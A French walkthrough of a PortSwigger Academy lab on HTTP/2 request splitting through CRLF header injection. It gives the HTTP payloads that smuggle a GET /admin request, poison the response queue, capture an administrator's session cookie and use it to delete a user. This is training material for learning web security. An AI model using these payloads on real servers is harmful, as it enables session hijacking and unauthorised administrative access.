---
icon: right-left
---

# Splitting HTTP/2 par injection CRLF

### HTTP/2 request splitting via CRLF injection

{% embed url="https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-request-splitting-via-crlf-injection" %}

Le front-end rétrograde les requêtes HTTP/2 vers HTTP/1 et ne nettoie pas correctement les en-têtes.\
Ce défaut permet une attaque de _request splitting_, utilisée ici pour empoisonner la file de réponses et accéder au panneau d’administration afin de supprimer l’utilisateur **carlos**.\
Un administrateur se connecte toutes les **10 secondes** et la connexion back-end est réinitialisée toutes les **10 requêtes**, ce qui permet de repartir facilement sur une connexion propre.

* Même si la requête est mal formée, le serveur ne renvoie aucun message d’erreur.
* Exemple de tentative en HTTP/2 :

```http
POST / HTTP/2
Host: 0a28000a0454ccd8800dee4e00990069.web-security-academy.net
Tranfer-Encoding: chunked

3
abc
X


```

Aucune erreur n’est générée.

* Ajout d’un en-tête personnalisé dans **Request Headers** (Burp) :

```http
Name: 
test
Value:
test
Transfer-Encoding: chunked
```

<figure><img src="../../.gitbook/assets/{0A5FD0EE-1A91-458D-9F1E-BBD73ABC0F88}.png" alt=""><figcaption></figcaption></figure>

* Avec une requête GET contenant un corps, le serveur précise que GET ne peut pas transporter de body, ce qui confirme que certaines validations existent mais restent insuffisantes pour les en-têtes injectés.

<figure><img src="../../.gitbook/assets/{A0203264-F761-42F9-8C20-92EC37260A94}.png" alt=""><figcaption></figcaption></figure>

#### Injection CRLF via les en-têtes en HTTP/2

En plaçant les en-têtes contrôlés via HTTP/2, l'injection CRLF est acceptée.\
On peut alors insérer une requête supplémentaire après la requête légitime lors du downgrade vers HTTP/1.

Exemple de charge utile smuggled :

```http
GET / HTTP/2
Host: 0a28000a0454ccd8800dee4e00990069.web-security-academy.net


```

<figure><img src="../../.gitbook/assets/{4A6F694D-B7C1-4688-B640-C53605E37F17}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{45299CA4-8B92-438C-A16A-81248ADC504E}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation

1. Injecter une requête smuggled ciblant :\
   **GET /admin HTTP/1.1**

<figure><img src="../../.gitbook/assets/{48C15764-C6B1-414B-9F0F-41B2496BB7FB}.png" alt=""><figcaption></figcaption></figure>

* Envoyer plusieurs requêtes afin que l’administrateur déclenche la réponse piégée.

```http
test

GET /admin HTTP/1.1
Host: 0a28000a0454ccd8800dee4e00990069.web-security-academy.net
```

* Intercepter la requête /admin du back-end contenant la **cookie de session de l’administrateur**.

<figure><img src="../../.gitbook/assets/{5B9706DF-9860-4B02-859D-1CBB6797028D}.png" alt=""><figcaption></figcaption></figure>

1. Réutiliser cette session volée pour accéder au panneau admin.
2. Depuis le panneau, supprimer l’utilisateur **carlos**.

<figure><img src="../../.gitbook/assets/{CAD15DFB-815C-443B-B0AB-28ABAA1E0FFC}.png" alt=""><figcaption></figcaption></figure>
